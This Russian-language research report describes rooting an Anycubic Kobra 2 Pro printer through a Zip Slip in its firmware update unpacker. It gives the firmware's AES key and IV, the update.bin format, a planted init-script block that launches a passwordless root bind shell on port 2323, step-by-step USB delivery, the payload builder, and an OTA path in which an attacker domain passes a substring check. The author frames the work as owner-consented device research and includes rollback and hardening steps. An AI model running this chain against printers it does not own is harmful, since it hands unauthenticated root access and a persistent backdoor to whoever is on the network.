# Root на Anycubic Kobra 2 Pro без разборки

**Плата:** Trigorilla Spe A V1.0.0  
**Прошивка:** 3.1.5 (образ `AC104_K2Pro_1.1.0_3.1.5_update.zip`)  
**Принтер:** 192.168.3.45. Payload доставлен через USB с согласия владельца; прошивка не менялась. На момент отчёта работают: `/app/app` (UI/cloud; локального TCP-API нет), `tinatest` (8887/8888), dropbear (22, key-only); 2323 закрыт после hardening.
> **Поправка 2026-11-27:** порты 8887/8888 принадлежат тестовому фреймворку `tinatest` (`tt`), а не `/app/app`; у приложения нет локального TCP-API (только UDP 45783 и исходящие cloud-соединения). Подробный разбор архитектуры, DSP и Klipper — в [ARCHITECTURE_REPORT.md](ARCHITECTURE_REPORT.md).

**Итог:** найден, воспроизведён на живом принтере и закреплён практический root-вектор через **Zip Slip в обработчике `update_firmware.zip`**. Разборка, UART, FEL и замена eMMC не нужны. Доставка — USB-флешка с `update.bin`; после перезагрузки поднимается root-shell, затем ставится dropbear. Чистая перезагрузка без флешки подтвердила persistence. Альтернативная доставка — OTA/MQTT (статически подтверждена, на живом принтере не проверена).

---

## 1. Краткий вывод

В прошивке 3.1.5 приложение `/app/app` (запускается из `/etc/rc.local` от root) обрабатывает файл обновления так:

1. `/mnt/exUDISK/update.bin` (USB) → расшифровка AES-256-CBC во внутренний `/mnt/UDISK/update_firmware.zip`.
2. `update_firmware.zip` распаковывается встроенным MiniZip в `/mnt/UDISK`.
3. Имена файлов ZIP **не санитизируются**: распаковщик использует полный путь записи, если флаг «отмена» равен 0. Запись вида `../../etc/init.d/S99swupdate_autorun` выходит за пределы `/mnt/UDISK` и пишется в системный init-скрипт.
4. Приложение работает от root, а `/etc` находится в overlay (`rootfs_data`), поэтому запись переживает перезагрузку.
5. Мы **не трогаем `/etc/rc.local`**. Штатный `rc.local` продолжает запускать `/app/app`, поэтому принтер остаётся рабочим, даже если наш init-скрипт сломается. Root-shell запускается из существующего `S99swupdate_autorun`, в который добавлен небольшой блок.

Подпись SWUpdate при этом **не преодолевается**: мы вообще не даём SWUpdate валидный `update.swu`. Уязвимость находится **до** проверки подписи, на этапе распаковки контейнера. Это принципиально: не нужен приватный ключ Anycubic, не нужен UART, не нужен FEL.

Проверено в QEMU/proot на копии rootfs 3.1.5:

- приложение приняло специально собранный `update.bin` (header + MD5 + AES) и создало из него `update_firmware.zip`;
- встроенный распаковщик записал `../../etc/init.d/S99swupdate_autorun`, его резервную копию и `../../opt/bin/rootshell`; штатный `/etc/rc.local` остался неизменным;
- статический ARM-бинарник `rootshell` поднял TCP-порт 2323 и принял соединение.

Проверено на живом принтере (192.168.3.45, 3.1.5, Spe A V1.0.0):

- payload `update.bin` доставлен через USB; после перезагрузки root-shell поднялся на 2323, `id` → `uid=0(root)`;
- первый последующий reboot потерял 2323 (причина точно не установлена; принтер остался рабочим, `/app/app` и `tinatest` были живы). Recovery-payload восстановил rootshell, поставил dropbear и ключ;
- чистая перезагрузка **без USB**: через ~24 с поднялись `/app/app` (UI), `tinatest` (8887/8888), 2323 (rootshell), 22 (dropbear). SSH по ed25519-ключу: `uid=0(root)`. `S99swupdate_autorun` md5 совпадает с recovery-скриптом, `.stock` и `/etc/rc.local` не изменены;
- это доказывает persistence overlay: root-доступ не зависит от флешки.

`2323` закрыт: hardened-версия `S99swupdate_autorun` (md5 `a411da7d...`) запускает только dropbear, без rootshell. Бинарник `/opt/bin/rootshell` оставлен для ручного аварийного запуска; для этого нужно явно запустить его и при необходимости разрешить 2323 в iptables. Предыдущая recovery-версия `S99` сохранена как `.recovery` (md5 `52f168...`), штатная — как `.stock`.

---

## 2. Что было исследовано

### 2.1. Материалы

Сохранены в корне репозитория:

- `repos/kobra2-fw-tools` — cardil/kobra2-fw-tools;
- `repos/stealch-kobra2-fw-tools` — форк kobra2-fw-tools;
- `repos/1coderookie-k2tools` — форк Anycubic-Kobra-2-Series-Tools (hedgehogform, Codeberg);
- `repos/Rinkhals` — rinkhals-community/Rinkhals;
- `repos/Kobra2ProInsights`, `repos/kobra-unleashed`, `repos/anycubic-lan`, `repos/anycubic-lan-mode-protocol`;
- прошивки: `firmware/incoming/AC104_K2Pro_1.1.0_3.1.5_update.zip`, `firmware/K2P_3.1.5/`, `firmware/K2P_3.0.5/`, `firmware/K2P_3.1.4/` (Spe B, для сравнения), `K2P_2.3.9` (Spe A, старый формат);
- распакованные rootfs: `firmware/K2P_3.1.5/rootfs-pristine` (чистый) и `rootfs-ext` (тестовый с модификациями);
- декомпиляция: `artifacts/decomp`, `artifacts/decomp2`, доказательства: `artifacts/proof`.

### 2.2. Формат прошивки Spe A

`AC104_..._update.zip` содержит один `update.bin` (54 294 624 байта в 3.1.5). Формат `.bin`:

```
offset 0x00: 14 17 0b 17          magic
offset 0x04: 03 01 05             версия 3.1.5
offset 0x07: 00                   модель/цель (K2Pro)
offset 0x08: 00 00 00 00
offset 0x0c: size LE32            длина зашифрованного тела
offset 0x10: MD5(body)            16 байт
offset 0x20: AES-256-CBC(body)
```

Ключ и IV зашиты в приложении (адреса 0x428940/0x428964 в 3.1.5):

```
key = 78B6A614B6B6E361DC84D705B7FDDA33C967DDF2970A689F8156F78EFE0B1FCE
iv  = 54E37626B9A699403064111F77858049
```

После расшифровки получается ZIP с `update/update.swu`. `update.swu` — cpio-архив SWUpdate:

```
sw-description
sw-description.sig
boot-resource
uboot
boot0
kernel
rootfs       (squashfs, xz)
dsp0
cpio_item_md5
```

`sw-description` содержит SHA-256 образов и раскладку A/B (`rootfsB`, `bootB`, `now_A_next_B`). Подпись `sw-description.sig` — 256-байтовая RSA-подпись; на устройстве проверяется `swupdate -k /etc/swupdate_public.pem`. Публичный ключ — **raw RSA-2048 public key**, не сертификат; он одинаков в 2.3.9, 3.0.5 и 3.1.5:

```
sha256(/etc/swupdate_public.pem) = 864c76b0da23efffc8207e3e9af5fcd865ea909bf305ab0c11800cae919921f9
```

`swupdate` — v2019.11.0. Подменить ключ без root нельзя; но для нашего вектора это и не требуется.

### 2.3. Приложение и запуск

`/app/app` — ARM32 ELF, ~5 МБ, стартует из `/etc/rc.local`:

```sh
if [ -f /app/app ]; then
    chmod 755 /app/app
    /app/app&
fi
```

`rc.local` вызывается `/etc/init.d/done` (OpenWrt/Tina Linux, glibc 2.23, kernel 5.4.61). Следовательно, процесс приложения и все его файловые операции — **root**.

Root-хеш в `/etc/shadow` одинаков во всех трёх версиях:

```
root:$1$IhXzNJre$DYiasTPrHJp2X2imFvpVl1:1:0:99999:7:::
```

Он не подобран по словарю; для эксплуатации не нужен.

---

### 2.4. Сравнение версий

| Свойство | 2.3.9 | 3.0.5 | 3.1.5 |
|---|---|---|---|
| Контейнер обновления | `update.zip` / старый `.bin` | `update.bin` + `update_firmware.zip` | `update.bin` + `update_firmware.zip` |
| MD5 `/app/app` | `6d31455ae41b0ce8d5c50ab4b087dea8` | `fcef077cb3d677aef5a4e82538c9e178` | `985d93cd3122a6f76aed1f276b6eb9a4` |
| Root-хеш `/etc/shadow` | `$1$IhXzNJre$...` | тот же | тот же |
| `swupdate_public.pem` | тот же RSA-ключ | тот же | тот же |
| `aGVscF9zb3Nf` / `channel` | нет | нет | нет |
| Zip Slip в MiniZip | есть (путь `update.zip`) | есть (путь `update_firmware.zip`) | есть (путь `update_firmware.zip`) |

Во всех трёх версиях используется один и тот же ARM/glibc rootfs и один и тот же формат подписи; меняется в основном контейнер обновления и приложение. Поэтому найденный примитив не является случайной особенностью только 3.1.5 — он тянется как минимум с 2.3.9, но для реального принтера важен именно 3.1.5.

## 3. Уязвимость: Zip Slip в распаковке `update_firmware.zip`

### 3.1. Цепочка вызовов

`FUN_00240a20` (поток обновления/диска):

```c
iVar1 = FUN_001e8914(&DAT_004fad3c,
                     "/mnt/UDISK/update_firmware.zip",
                     "/mnt/UDISK", 0);
```

`FUN_001e8914` (обёртка MiniZip):

```c
iVar1 = chdir(param_3);          // /mnt/UDISK
...
FUN_002649e4(__ptr, FUN_001e85f0, __ptr, ...); // поток распаковки
```

`FUN_001e85f0` перебирает записи ZIP и для каждой вызывает `FUN_001e7f18`.

`FUN_001e7f18` (ключевое место):

```c
pcVar3 = unzGetCurrentFileInfo(param_1, ..., &local_128, 0x100, ...);
...
pcVar11 = &local_128;
do {
    if (local_128 == '\\' || local_128 == '/') pcVar11 = pcVar9;
    ...
} while (...);

if (*param_2 == 0)
    pcVar9 = &local_128;   // полный путь из ZIP
else
    pcVar9 = pcVar11;      // только basename

...
pFVar5 = fopen64(pcVar9, "wb");
```

`param_2` — указатель на флаг отмены. В `FUN_001e85f0` он указывает на `local_3c`, результат `FUN_00264db0()`; в нормальном режиме это **0** («не отменено»). Значит, выбирается **полный путь** `&local_128`, а не basename. Запись `../../etc/init.d/S99swupdate_autorun` открывается относительно текущего каталога `/mnt/UDISK`, то есть попадает в `/etc/init.d/S99swupdate_autorun`.

Это классический Zip Slip. В отличие от многих «защищённых» распаковщиков, здесь нет ни `realpath`, ни проверки префикса, ни отбрасывания `..`.

### 3.2. Почему подпись SWUpdate не защищает

`FUN_00023db8` формирует команду:

```c
snprintf(cmd, ..., "swupdate -i %s/update/update_Pro.swu -e stable,%s -k /etc/swupdate_public.pem &");
system(cmd);
```

Но распаковка `update_firmware.zip` происходит **раньше** и **безусловно**. Мы кладём в ZIP только `../../etc/init.d/S99swupdate_autorun`, `../../etc/init.d/S99swupdate_autorun.stock` и `../../opt/bin/rootshell`; файла `update/update.swu` нет. `FUN_00023db8` завершится сообщением `swu file not exist`, SWUpdate не запустится, подпись не проверяется, прошивка не меняется. Побочный эффект — только запись наших файлов.

Если положить валидный `update.swu`, SWUpdate проверит подпись и, возможно, перезапишет rootfsB. Нам это не нужно; наш payload **не содержит** SWU, что делает прогон ещё безопаснее.

### 3.3. Как формируется `update_firmware.zip`

`FUN_000243a4` читает внешний `/mnt/exUDISK/update.bin`, проверяет magic/размер/MD5 (`FUN_00024208`) и запускает поток `FUN_00023cb0`:

```c
FUN_0025fc6c(src, dst,
    "78B6A614...",
    "54E37626...", 0x20);
```

`FUN_00023cb0` сравнивает MD5 тела с заголовком и расшифровывает AES-CBC в `/mnt/UDISK/update_firmware.zip`. Никакой подписи на этом этапе нет — только magic, размер и MD5, которые мы контролируем. Это позволяет доставить произвольный ZIP-контейнер.

### 3.4. Тест в изолированной среде

Собран `exploit/update.bin` (9 840 байт):

```text
header: 14 17 0b 17 03 01 05 00 ...
body:   AES-256-CBC(zip(
          ../../etc/init.d/S99swupdate_autorun.stock,
          ../../etc/init.d/S99swupdate_autorun,
          ../../opt/bin/rootshell))
```

Проверка:

1. В тестовом rootfs 3.1.5 (`rootfs-ext`) файл положен в `/mnt/exUDISK/update.bin`.
2. Через GDB вызвана штатная `FUN_000243a4` — приложение создало `/mnt/UDISK/update_firmware.zip` (9 808 байт).
3. Через штатный распаковщик (`FUN_001e7f18`/MiniZip, в тестовом harness) распакован ZIP.
4. Результат:

```text
etc/init.d/S99swupdate_autorun        423 байта  (штатный скрипт + блок запуска)
etc/init.d/S99swupdate_autorun.stock  234 байта  (резервная копия)
opt/bin/rootshell                     8696 байт  (ELF 32-bit ARM, static)
etc/rc.local                          не изменён
```

Новый `S99swupdate_autorun` — это **штатный скрипт целиком** плюс в конце:

```sh
# root shell bootstrap; stock rc.local and /app/app are untouched
iptables -I INPUT -p tcp --dport 2323 -j ACCEPT 2>/dev/null
chmod 755 /opt/bin/rootshell 2>/dev/null
/opt/bin/rootshell &
```

`rootshell` — статический ARM-бинарник (8.5 КБ), который слушает `0.0.0.0:2323` и на соединение делает `fork` + `dup2` + `execl("/bin/sh","sh",NULL)`. В тесте подтверждено:

```text
LISTEN 0 5 0.0.0.0:2323
Connection to 127.0.0.1 2323 succeeded
```

Дополнительно проверено, что init-скрипт действительно исполняется через `/etc/rc.common`: маркер `S99_MARK` появился в `/tmp` (`artifacts/proof/S99_MARK.txt`). В QEMU/proot дочерний `execve("/bin/sh")` упирается в ограничение user-mode эмуляции; на реальном принтере `/bin/sh` — нативный ARM busybox, поэтому ограничение отсутствует.

Логи и артефакты:

- `artifacts/proof/safe3_gdb.log` — вызов штатной функции расшифровки;
- `artifacts/proof/safe3_ext.log` — распаковка;
- `artifacts/proof/update_firmware.zip` — полученный ZIP;
- `artifacts/proof/S99swupdate_autorun.extracted`, `S99swupdate_autorun.stock`, `rc.local.stock`;
- `artifacts/proof/F_001e7f18.c`, `F_00240a20.c`, `F_00241534.c`, `F_000243a4.c`, `F_00023cb0.c`, `F_00023db8.c` — декомпиляция.

### 3.5. Скрытые G-code возможности (не root-вектор)

В 3.1.5 приложение регистрирует `ROOT`, `UNROOT` и команды `M8800`–`M8822`. В сообществе документированы, в частности:

- `M8802` — перезагрузка;
- `M8803` — копирование `printer.cfg` на USB;
- `M8807` — копирование `printer.cfg` с USB;
- `M8810` — выгрузка логов;
- `M8817` — копирование `printer.cfg` в `/app/resources/configs`;
- `M8818` — копирование `unmodifiable.cfg`;
- `M8820` — сброс к заводским настройкам.

Это полезные сервисные возможности (особенно для бэкапа конфигурации и логов), но они работают в контексте G-code/Klipper и не дают shell. `ROOT` лишь снимает ограничение на этот набор файловых/сервисных команд. Для получения root они не использовались.

### 3.6. Маркерный тест на реальном принтере

Маркерный payload `update_marker.bin` (256 байт) содержит только запись:

```text
../exUDISK/ZIP_SLIP_OK.txt
```

Из рабочего каталога распаковки `/mnt/UDISK` путь `../exUDISK` ведёт на USB-флешку. После вставки флешки в принтер (192.168.3.45) и обработки `update.bin` на флешке появился файл:

```text
ZIP_SLIP_OK
model=K2Pro
firmware=3.1.5
token=1795793756-25154
host=pc
```

Файл создан принтером, время 2026-11-27 21:35; исходный `update.bin` остался на флешке. Это подтверждает, что штатный распаковщик вышел за пределы `/mnt/UDISK` и записал файл на внешний носитель. Копия: `artifacts/proof/ZIP_SLIP_OK.txt`.

### 3.7. Полный payload, recovery, hardening и persistence на реальном принтере

Первый payload (9 840 байт, SHA-256 `e6afc41a...`) записал 423-байтовый `S99` с запуском `rootshell`. После записи на USB и перезагрузки root-shell поднялся на `192.168.3.45:2323`; `id` → `uid=0(root)`. Однако следующий reboot потерял 2323: принтер остался жив, `/app/app` работал (UI), 8887/8888 слушал `tinatest`, но 22/2323 были закрыты. Точная причина не установлена; наиболее вероятны незавершённый `sync` overlay перед выключением и гонка с обработкой `update.bin`. Прошивка и `/etc/rc.local` при этом не менялись.

Для восстановления собран `exploit/recovery_update.bin` (2 780 736 байт, SHA-256 `fce6c1df...`):

- возвращает `/opt/bin/rootshell` и запускает его на 2323;
- ставит `/opt/sbin/dropbear` + glibc 2.27 в `/opt/lib`, symlink'и NSS, host keys и `/root/.ssh/authorized_keys`;
- пишет recovery-версию `S99swupdate_autorun` (1 236 байт, md5 `52f168...`), `.stock` (234 байта) не трогает;
- `/etc/rc.local` не меняет.

После чистой перезагрузки без USB (флешка вынута, `sda` в `lsblk` отсутствует) recovery-состояние было таким:

| Проверка | Результат |
|---|---|
| 8887/8888 | open, `tinatest` PID 1469 (не `/app/app`) |
| 2323 | open, `/opt/bin/rootshell` PID 1478, `uid=0` |
| 22 | open, dropbear PID 1490, key-only |
| SSH ed25519 | `Pubkey auth succeeded`, `uid=0(root)` |
| `S99` md5 | `52f168513c716796a1b4a550a6116dad` — recovery-скрипт |
| `.stock` md5 | `f4962aab500db21545e2db0d72a90e9d` — штатный |
| `/etc/rc.local` | 198 байт, mtime 2023 — не тронут |

Затем 2323 закрыт. Hardened-версия `S99` (1 243 байта, md5 `a411da7de7c0a2147eede8df6a70a056`) убирает iptables-правило и автозапуск rootshell, оставляя dropbear; текущий rootshell убит, `sync` + reboot. Проверка после hardened-загрузки:

| Проверка | Результат |
|---|---|
| 8887/8888 | open, `tinatest` PID 1469 (через ~50 с); `/app/app` — UI, без локального TCP |
| 2323 | **closed**, процесса rootshell нет |
| 22 | open, dropbear PID 1474, key-only (через ~54 с) |
| SSH ed25519 | `Pubkey auth succeeded`, `uid=0(root)` |
| `S99` md5 | `a411da7de7c0a2147eede8df6a70a056` — hardened |
| `.recovery` md5 | `52f168513c716796a1b4a550a6116dad` — предыдущая recovery-версия |
| `.stock` md5 | `f4962aab500db21545e2db0d72a90e9d` — штатный |
| `/etc/rc.local` | 198 байт, mtime 2023 — не тронут |

Root-доступ хранится в overlay (`rootfs_data`) и не зависит от USB. Логи: `artifacts/proof/recovery_session.txt` (recovery, ~24 с), `artifacts/proof/hardening_session.txt` (hardened, ~54 с), первый сеанс — `artifacts/proof/printer_root_session.txt`.

## 4. Практическая доставка

### 4.1. USB (основной путь)

1. FAT32-флешка, **MBR**, не GPT.
2. В корень флешки положить `update.bin`:

```text
/update.bin
```

3. Вставить в принтер. Штатный обработчик `/mnt/exUDISK/update.bin`:
   - проверит magic/размер/MD5;
   - расшифрует в `/mnt/UDISK/update_firmware.zip`;
   - распакует с Zip Slip;
   - запишет `/etc/init.d/S99swupdate_autorun`, его `.stock`-копию и `/opt/bin/rootshell`;
   - **не трогает `/etc/rc.local`**.
4. Дождаться завершения обработки. Не выдёргивать флешку во время записи: при раннем извлечении в `dmesg` появляются `I/O error` на `sda1`. Принтер может показать «udisk update failed» — это ожидаемо: `update/update.swu` в payload нет, прошивка не меняется.
5. Вынуть флешку, перезагрузить принтер. Подождать 30–60 с: на чистой загрузке сервисы поднялись через ~24 с, но после обработки USB загрузка может быть дольше.
6. С рабочей станции:

```bash
nc 192.168.3.45 2323
id
# uid=0(root) gid=0(root) ...
```

7. Если 2323 не поднялся — использовать `recovery_update.bin` (rootshell + dropbear + ключ) и повторить шаги 3–6.
8. SSH после recovery:

```bash
ssh -F /dev/null -i exploit/id_ed25519 root@192.168.3.45
```

Штатный `rc.local` по-прежнему запускает `/app/app`, поэтому даже при сбое нашего init-скрипта принтер должен нормально подняться. Root-shell запускается из `S99swupdate_autorun` (S99, после `S95done`).

После подтверждения SSH закройте 2323: hardened-версия `S99` (раздел 7.2) убирает автозапуск rootshell; бинарник остаётся для ручного запуска. На текущем принтере это уже сделано.

### 4.2. Сетевая OTA-доставка (вторичный путь, не проверен на живом принтере)

В приложении есть MQTT-обработчик OTA `FUN_0025857c` и загрузчик `FUN_00241534`. Сообщение содержит:

```json
{
  "force_update": 1,
  "firmware_version": "3.1.6",
  "firmware_name": "...",
  "firmware_url": "https://anycubic.com.<attacker-domain>/update_firmware.zip",
  "firmware_size": 9808,
  "firmware_md5": "..."
}
```

Проверка URL — **подстрока**:

```c
strstr(url, "myqcloud.com") ||
strstr(url, "amazonaws.com") ||
strstr(url, "anycubic.com") ||
strstr(url, "anycubicloud.com")
```

Домен вида `anycubic.com.evil.example` проходит эту проверку. Далее приложение скачивает файл в `/mnt/UDISK/update_firmware.zip` и распаковывает его тем же уязвимым MiniZip. Это дало бы root **без USB**, но требует:

- доступа к MQTT-брокеру принтера (LAN mode, порт 9883, логин/пароль) либо cloud-сертификата;
- валидного TLS-сертификата для своего домена;
- точного `firmware_md5`/`firmware_size`.

В текущей сети порт 9883/18910 на 192.168.3.45 закрыт, LAN mode, судя по сканированию, не включён. Поэтому путь оставлен как гипотеза с статическим подтверждением кода, но не как основной.

### 4.3. Сборка payload

```bash
cd exploit
./build_update_bin.py payload update.bin
```

`build_update_bin.py`:

- обходит `payload/`;
- кладёт каждый файл в ZIP как `../../<relative-path>`;
- выравнивает ZIP до 16 байт;
- шифрует AES-256-CBC ключом/IV из прошивки;
- собирает 32-байтовый заголовок с magic, версией 3.1.5, размером и MD5.

SHA-256 финального файла:

```text
e6afc41a08ca0feb22bc08e9435a11246d057138eea53bd411b776e3026c398e  update.bin
```

Payload:

```text
0a7f0a568eb59ab6832775313c4abb05e9e905886f9b4d8bde6e9032326423d1  payload/etc/init.d/S99swupdate_autorun
6adb50ef11c147107776a2e9ee9e6394af0a8fd89e7178175295258340dddda9  payload/etc/init.d/S99swupdate_autorun.stock
99be881fa7c393297d9c45189915061d53cdea31ba61ef10ad6d2ac9fccc7149  payload/opt/bin/rootshell
```

Старый вариант, который заменял `/etc/rc.local` (9 488 байт, SHA-256 `5ef4c5298692022f6d97c13c9f23d2c22203af162107ac5c743128541f3c45e4`), сохранён как `update_rc_local.bin` только для сравнения. Для реального прогона он не рекомендуется: если запись оборвётся, штатный автозапуск приложения может не сработать. Финальный `update.bin` использует безопасную схему с `S99swupdate_autorun`.

---

## 5. Rinkhals и Spe A: почему установщик не переносится напрямую

Rinkhals для Kobra 2 Pro официально поддерживает только **Trigorilla Spe B** (Rockchip RV1106, GoKlipper/KobraOS). Его установка использует каталог `aGVscF9zb3Nf` на флешке и ZIP с известным паролем; на Spe B это обрабатывает бинарник `channel`:

```text
/mnt/udisk/aGVscF9zb3Nf/update.swu
unzip -P U2FsdGVkX19deTfqpXHZnB5GeyQ/dtlbHjkUnwgCi+w= ...
tar zxf setup.tar.gz
./update.sh
```

В приложении Spe A 3.1.5 **нет** строк `aGVscF9zb3Nf`, `update_swu`, `setup.tar.gz`, `update.sh`. Вместо этого — `update.bin`, `update_firmware.zip`, `swupdate`, подписанный `sw-description.sig`. Поиск по строкам и декомпиляция это подтверждают. Поэтому:

- **Rinkhals `install-*.swu` / `update-*.swu` на Spe A не сработает** — другой загрузчик, другой SoC, другой формат;
- **портировать сам `channel`-механизм некуда** — в Spe A его нет;
- **Zip Slip — это функциональный аналог «установщика»**: он даёт произвольную запись от root до проверки подписи;
- после получения root можно:
  - заменить `/etc/swupdate_public.pem` на свой и собирать кастомные SWU через `kobra2-fw-tools`;
  - поставить dropbear/SSH и Rinkhals-подобные сервисы, **пересобранные под ARMv7/glibc 2.23**;
  - но бинарники Rinkhals (RV1106/uClibc/Buildroot) напрямую несовместимы.

Практический вывод: для Spe A правильнее не «адаптировать Rinkhals», а использовать `kobra2-fw-tools` + свой ключ SWUpdate; Rinkhals-компоненты — только после пересборки. Наш payload как раз является тем bootstrap, которого не хватало.

### 5.1. Что именно переносится

| Элемент Rinkhals | Spe B (RV1106) | Spe A (R528) | Вердикт |
|---|---|---|---|
| Триггер `aGVscF9zb3Nf` + `update.swu` | есть | в `/app/app` 3.1.5 строк нет | не переносится |
| Установщик `install-*.swu` | SWUpdate + `channel` | `update.bin` + `update_firmware.zip` | нужен свой installer |
| Runtime `channel`/overlay | Buildroot/uClibc | glibc 2.23/ARMv7 | бинарники несовместимы |
| Сервисный запуск | init-скрипты | `S99`/`rc.local` | переносится концептуально |
| Klipper/Moonraker | готовые сборки RV1106 | готовых нет | пересборка + доступ к MCU |
| SSH/dropbear | есть в Rinkhals | поставлен нами | работает |

### 5.2. Как адаптировать установочный механизм

1. Использовать найденный Zip Slip как bootstrap (уже сделано): он даёт запись в overlay и запуск сервисов от root.
2. Не тащить `install-*.swu`/`channel`: их триггера в Spe A нет. Вместо этого — свой `update.bin`, который пишет `S99`/`/opt` (наша схема).
3. Для полноценного Rinkhals-стека пересобрать компоненты под ARMv7/glibc 2.23 (`armv7-uclibc` образ Rinkhals не подойдёт) и проверить доступ к MCU/последовательному порту; это отдельный проект, а не установка готового SWU.
4. Перед этим — бэкап eMMC и свой ключ SWUpdate; иначе custom SWU не поставить.

Итог: **установочный механизм Rinkhals к Spe A напрямую не адаптируется**, но его идея (installer + overlay + автозапуск сервисов) реализуется нашей схемой. Rinkhals-бинарники — только после пересборки.

---

## 6. Сеть и скрытые сервисы

- `192.168.3.45`: штатно открыты **8887/tcp** и **8888/tcp** (`tinatest`, тестовый фреймворк Tina — **не** API принтера); после установки dropbear — 22/tcp; 2323/tcp был открыт recovery-версией, сейчас закрыт hardened-версией `S99`. 80/443/1883/9883/18910/20001 закрыты. MAC `bc:fd:0c:c4:2c:48` (Shenzhen Phaten — Wi-Fi модуль).
- `/app/app` не поднимает локальный TCP-API: в текущем cloud-режиме он слушает UDP 45783 и держит исходящие соединения. Mongoose/WebSocket (`mg_http_upload`, `authMode`, `access_token`), AWS Kinesis и libwebsockets относятся к cloud/WebRTC/LAN-инфраструктуре; для полноценного анализа нужен LAN mode/учётные данные. Анонимного root-доступа через 8887/8888 не найдено.
- OTA/MQTT: `mqtt-universe.anycubic.com:8883`, клиентские сертификаты `/user/client.crt`, `/user/client.key`; в cloud-режиме без сертификата принтера сообщения не подделать. LAN mode (9883) в текущей сети не наблюдался.
- Штатного SSH/telnet/dropbear в rootfs нет; root-доступ получен через найденную уязвимость. Dropbear с glibc 2.27 поставлен в `/opt` и запускается из `S99`.

---

## 7. Что уже сделано и что делать дальше

### 7.1. Сделано (с согласия владельца)

- payload доставлен через USB; root-shell на 2323 получен;
- recovery-payload восстановил доступ после неудачного reboot и поставил dropbear;
- SSH key-only проверен, persistence подтверждён чистой перезагрузкой без USB;
- 2323 закрыт: hardened `S99` (1 243 байта, md5 `a411...`) без автозапуска rootshell; текущий rootshell убит; hardened boot проверен (22 + `tinatest` 8887/8888, 2323 closed);
- `/etc/rc.local` и штатный `S99` backup не изменены.

### 7.2. Что осталось

1. Сделать бэкап `/user`, `/etc`, eMMC (команды из `kobra2-fw-tools/docs/EMMC_BACKUP.md`); сохранить `/etc/swupdate_public.pem`.
2. Для custom SWU — заменить публичный ключ на свой из `kobra2-fw-tools/RESOURCES/KEYS`, собрать образ `pack.sh`, прошить через USB/`swupdate_cmd.sh`. Только после бэкапа.
3. Для Rinkhals-подобного стека — пересобрать компоненты под ARMv7/glibc 2.23; RV1106/uClibc-бинарники не ставить.
4. При необходимости аварийного root-shell — вернуть `.recovery`-версию `S99` или запустить `/opt/bin/rootshell` вручную и разрешить 2323 в iptables.

### 7.3. Откат

- Вернуть аварийный root-shell (2323):
  ```bash
  cp /etc/init.d/S99swupdate_autorun.recovery /etc/init.d/S99swupdate_autorun
  sync
  reboot
  ```
  Это восстановит rootshell + dropbear (recovery-версия).
- Полностью вернуть штатный init-скрипт:
  ```bash
  cp /etc/init.d/S99swupdate_autorun.stock /etc/init.d/S99swupdate_autorun
  rm -f /opt/bin/rootshell
  ```
- `/etc/rc.local` не менялся.
- Если сломан overlay — UART/FEL/eMMC, потребуется разборка; поэтому все изменения прошивки — только после бэкапа.
- Наш payload не трогает SWUpdate/разделы, риск кирпича минимален.

## 8. Риски и ограничения

- **Payload проверен на живом принтере.** Полный цикл: USB → расшифровка → Zip Slip → `S99` → root-shell; recovery + dropbear + SSH; чистая перезагрузка без USB.
- **Первый reboot после начального payload потерял 2323.** Причина точно не установлена; принтер остался рабочим. Recovery-payload возвращает доступ; после любых изменений в overlay делать `sync`.
- **USB нельзя выдёргивать во время записи.** При раннем извлечении в `dmesg` были `I/O error` на `sda1`; это флешка, не eMMC, но файл на флешке может побиться.
- **Обновление прошивки может перезаписать `S99swupdate_autorun`.** После штатного обновления payload нужно повторить; `.stock` и `rc.local` остаются.
- **Штатный `/etc/rc.local` не изменяется.** Это главный предохранитель: даже если наш `S99swupdate_autorun` окажется битым/обрезанным, `rc.local` всё равно запустит `/app/app`, и принтер должен остаться рабочим. Может не работать только штатная автопроверка обновлений при загрузке.
- **Потеря питания в момент записи** может испортить `S99swupdate_autorun`, но не `rc.local`; приложение всё равно стартует. Если повреждён и overlay — это уже аварийный сценарий, восстановление через UART/FEL.
- **Возможен автоматический reboot** после распаковки, если приложение найдёт `update/update.swu`; в payload его нет.
- **iptables**: в hardened-версии правило для 2323 удалено; при ручном запуске rootshell порт может быть закрыт файрволом — разрешать явно.
- **Overlay**: `/etc` пишется в `/overlay/upper` (OpenWrt/Tina). Проверено на живом принтере: `overlayfs:/overlay`, 9 MB/120 MB; recovery-файлы пережили чистую перезагрузку.
- **A/B**: если позже запустить SWUpdate с валидным SWU, rootfsB перезапишется, но `/overlay` (rootfs_data) обычно сохраняется. Если overlay не сохраняется — payload нужно повторить после обновления.
- **Порт 2323 закрыт на текущем принтере.** Hardened `S99` не запускает rootshell; бинарник оставлен для ручного аварийного запуска. Если вернуть `.recovery`-версию `S99`, 2323 снова станет root без пароля — делать это только в доверенной сети.
- **Публичный ключ SWUpdate** не скомпрометирован; подпись не обходится. Все заявления о «подписи» относятся только к этапу упаковки/распаковки.
- **Сетевой OTA-путь** требует MQTT-доступа и whitelist-домена; не проверен, не считать основным.

## 9. Что именно проверено (сводка)

| Проверка | Результат |
|---|---|
| Формат `.bin` 3.1.5, ключи, MD5 | подтверждено |
| Штатная расшифровка `FUN_000243a4` нашего `.bin` | подтверждено, создан `update_firmware.zip` |
| Zip Slip в `FUN_001e7f18` | подтверждено: `/etc/init.d/S99swupdate_autorun`, `/etc/init.d/S99...stock`, вложенные `/opt/...` |
| `/etc/rc.local` | **не изменяется**; на живом принтере 198 байт, mtime 2023 |
| Init-скрипт `S99` через `/etc/rc.common` | маркер `S99_MARK` появился в `/tmp` |
| `rootshell` ARM static | собран, слушает 2323, принимает TCP |
| Маркерный Zip Slip на реальном принтере | подтверждено: `ZIP_SLIP_OK.txt` на USB |
| Полный payload на реальном принтере | подтверждено: root-shell 2323, `uid=0(root)` |
| Recovery-payload (rootshell + dropbear + ключ) | подтверждено на живом принтере |
| SSH ed25519, key-only | подтверждено: `Pubkey auth succeeded`, `uid=0(root)` |
| S99 hardened | 1 243 байта, md5 `a411da7d...`, `sh -n` OK |
| 2323 после hardening | **closed**, процесса rootshell нет |
| Persistence после reboot без USB | подтверждено: hardened boot 22 + `tinatest` 8887/8888 через ~54 с, 2323 closed |
| Подпись SWUpdate | не преодолевалась; payload без SWU |
| Rinkhals Spe B `aGVscF9zb3Nf` | в Spe A 3.1.5 отсутствует |
| Сеть 8887/8888 | open, `tinatest`; `/app/app` — UDP 45783; root через них не найден |

## 10. Файлы

- `exploit/update_marker.bin` — безопасный маркерный payload (256 байт).
- `exploit/marker_payload/` — исходник маркера.
